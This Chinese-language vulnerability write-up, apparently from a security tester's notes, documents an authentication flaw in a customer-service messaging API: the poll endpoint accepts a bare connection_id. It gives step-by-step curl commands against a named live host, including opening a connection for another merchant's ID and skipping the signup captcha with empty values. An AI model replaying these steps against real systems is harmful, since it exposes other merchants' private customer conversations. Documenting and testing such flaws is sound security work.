# 客服系统 GET /api/v1/poll/messages 不校验认证头：`connection_id` 本身就是唯一访问凭证

## 适用面 / 指纹

- 自研客服 / 商户共用消息平台，SPA 前端 + `/api/v1/*` JSON API，响应信封 `{code,message,data,success}`。
- 实时通道是 HTTP 轮询：`POST /api/v1/poll/connect` 建连 → `GET /api/v1/poll/messages?connection_id=...` 拉消息。
- 同站并存：`/api/v1/auth/*`、`/api/v1/merchant/*`、`/api/v1/sse/connect`、`/api/v1/super-admin/*`。
- `connection_id` 形态：`poll_<19 位纳秒时间戳>_<8 位 hex>`（本例 `poll_<REDACTED>`），**不可预测**，只能从建连接口取。

## 根因（两条叠加才形成完整读链路）

1. **`GET /api/v1/poll/messages` 完全不校验 `Authorization`**
   —— 不校验 Bearer、不校验 Cookie、不校验任何认证头。服务端只按 `connection_id` 检索通道。
   ⇒ `connection_id` 实际是 **capability token（能力凭证）**，与调用方身份彻底解绑。
2. **`POST /api/v1/poll/connect` 不校验 `merchant_id` 归属**（同族缺陷，本条的前置）
   —— 持任意一个合法商户 JWT（本例自有 `merchant_id=<own>`）即可为**他人** `merchant_id=<victim>` 建连并拿到 `connection_id`。
   （该建连缺陷本身另有条目，本条只负责"拿到 ID 之后怎么用"。）

组合链路：

```
自有商户 JWT ──► POST /api/v1/poll/connect {"merchant_id": <victim>} ──► 200 + connection_id
                                                                          │
                                        ┌─────────────────────────────────┘
                                        ▼
              GET /api/v1/poll/messages?connection_id=<ID>   ← 无需任何 token，持续拉取该队列
```

## 前置条件

- 任意一个合法商户 access JWT（可自助注册：注册时 `captcha_id`/`captcha_code` 传空串即跳过图形码 → 邮箱验证 → 登录取 token）。
- 已知目标 `merchant_id`（本例 `<victim>`）。
- **必须 `curl --noproxy '*'` 直连**：该站对平台 mitm 代理会掐断 TLS（`error:0A000126 unexpected eof`）= 全阴性假结论。
- 串行 ≥3.4s，零 Cookie。

## 第 0 步：双基线（缺一不可，排除"通配放行"）

```bash
H='https://chat.xymzf.cn'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -k -A "$UA")

curl "${C[@]}" "$H/api/v1/poll" -o /dev/null -w '%{http_code}|%{size_download}\n'
# → 404 | "404 page not found"  ⇒ /api/v1/poll 前缀不是 SPA 兜底
```

## 第 1 步：用自有 JWT 为他人 merchant_id 建连

```bash
TOK='<own merchant access JWT>'
curl "${C[@]}" -X POST "$H/api/v1/poll/connect" \
     -H 'Content-Type: application/json' -H "Authorization: Bearer $TOK" \
     -d '{"client_type":"merchant","merchant_id":<victim>}' -w ' [%{http_code} %{size_download}B]\n'
```

```json
{"code":200,"message":"连接成功","data":{
  "connection_id":"poll_<19位纳秒时间戳>_<8hex>",
  "config":{"connection_timeout":1800,"heartbeat_interval":30,"max_message_count":100,"poll_timeout":30},
  "server_time":"..."},"success":true}
```

→ `200 | 268B`。记下 `connection_id`。

## 第 2 步：带 Authorization 轮询（正常态基线）

```bash
CID='poll_<...>'
curl "${C[@]}" "$H/api/v1/poll/messages?connection_id=$CID&timeout=0" \
     -H "Authorization: Bearer $TOK" -w ' [%{http_code} %{size_download}B]\n'
```

```json
{"code":200,"message":"轮询成功","data":{
  "messages":null,"events":null,"has_more":false,
  "next_poll_time":"...","server_time":"...","recommended_interval":1000},"success":true}
```

→ `200 | 243B`。

## 第 3 步：删掉整个 Authorization 头 —— 同一 connection_id 仍然可用（核心判据）

```bash
curl "${C[@]}" "$H/api/v1/poll/messages?connection_id=$CID&timeout=0" \
     -w ' [%{http_code} %{size_download}B]\n'
# 注意：完全没有 Authorization / Cookie / 任何认证头
```

→ 仍然 `200 | 243B`，与第 2 步**除时间戳外逐字段同形**。

## 第 4 步：阴性对照 —— 伪造 connection_id

```bash
curl "${C[@]}" "$H/api/v1/poll/messages?connection_id=poll_deadbeef_1234&timeout=0" \
     -w ' [%{http_code} %{size_download}B]\n'
```

→ `410 | 80B` `{"code":410,"message":"连接已失效，请重新建立连接","success":false}`

**判据**：`200` 与 `410` 两态可分 ⇒ 服务端**确实按 `connection_id` 检索通道**（查到了就返回数据），
不是"无条件放行"，该 ID 就是唯一访问因子。
（若伪造 ID 也回 200，本结论不成立，属通配放行。）

## 第 5 步：角色隔离对照（界定缺陷范围）

```bash
curl "${C[@]}" "$H/api/v1/super-admin/sessions" -H "Authorization: Bearer $TOK" -w ' [%{http_code} %{size_download}B]\n'
# → 403 需要超级管理员权限
curl "${C[@]}" "$H/api/v1/merchant/sessions" -H "Authorization: Bearer $TOK" -w ' [%{http_code} %{size_download}B]\n'
# → 404
```

⇒ 缺陷范围限定在 merchant 角色的 poll 通道内，**不是**整个 API 无鉴权。

## 第 6 步：写面复用测试（如实记录失败）

```bash
curl "${C[@]}" -X POST "$H/api/v1/poll/send" \
     -H 'Content-Type: application/json' -H "Authorization: Bearer $TOK" \
     -d '{"connection_id":"'"$CID"'","content":"probe"}' -w ' [%{http_code} %{size_download}B]\n'
# → 410 连接已失效（本例建连 22:42、复测 22:49，超过 connection_timeout=1800s）
```

写面受 `connection_timeout=1800` 限制；本轮未完成消息注入。要复现写面，需在 30 分钟内、用新鲜 `connection_id` 立刻重放。

## 影响边界（据实收口，medium）

**已实证**
1. 带 token 轮询 → `200 | 243B`；
2. 去掉整个 `Authorization` 头，同一 `connection_id` → 仍 `200 | 243B`，除时间戳逐字段同形；
3. 伪造 `connection_id` → `410 | 80B` ⇒ 两态可分，证明是按 ID 查表而非无条件放行；
4. 角色隔离在位（super-admin 403 / merchant-sessions 404）。

**未成立 / 未验证**
1. 本轮目标队列为空（`messages:null / events:null / has_more:false`），**未取到任何他人消息正文**；
2. `connection_id` 不可预测，必须先从建连接口取得，不能靠猜 ID 横向批量拉取；
3. 未完成写面注入（超时）。

**危害**：一旦 `connection_id` 泄露（URL 进日志、Referer、前端埋点、浏览器历史、共享终端、SSRF 日志回显等），
**任何人无需任何凭据即可持续拉取该商户/用户的实时消息队列**，内含客服会话消息、用户标识与业务对话内容。
服务端无 IP 绑定、无 UA 绑定、无一次性使用约束、无过期外的吊销手段。

## 与既有条目的差异（避免重复劳动）

- 已有一条覆盖 `POST /api/v1/poll/connect` 零凭据签发 session + `POST /api/v1/chat/messages/system` 零鉴权**写入**伪系统消息；
- **本条**覆盖 `GET /api/v1/poll/messages` **读取面完全不校验 Authorization**、`connection_id` 即能力凭证。
- 两者端点不同、判据不同（本条核心是 `200 vs 410` 两态 + 去头同形），可互相引用但不可互替。

## 失败 / 假阴性排查

| 现象 | 原因 |
|---|---|
| `error:0A000126 unexpected eof` / 全超时 | 走了代理 → 必须 `--noproxy '*'` |
| 建连 401 | JWT 过期或 `client_type` 取值不对（本例 `merchant`） |
| 轮询 410 | `connection_id` 超过 `connection_timeout=1800s`，需重新建连 |
| 去掉头后 401 | 该实例已修；本结论不成立 |
| 伪造 ID 也回 243B | 通配放行，本判据不成立（要看 410 对照） |
| 打主站前端域 | 应打 `chat.<主域>` 这个 API/应用域，前端域多为 SPA 壳 |

## 复现纪律

只读轮询；只用自建账号为自己/指定测试 merchant 建连；不遍历 `connection_id`、不批量拉取、不投递消息。
`connection_id` 属能力凭证，落盘/上报前一律脱敏为 `poll_<ts>_<8hex>`。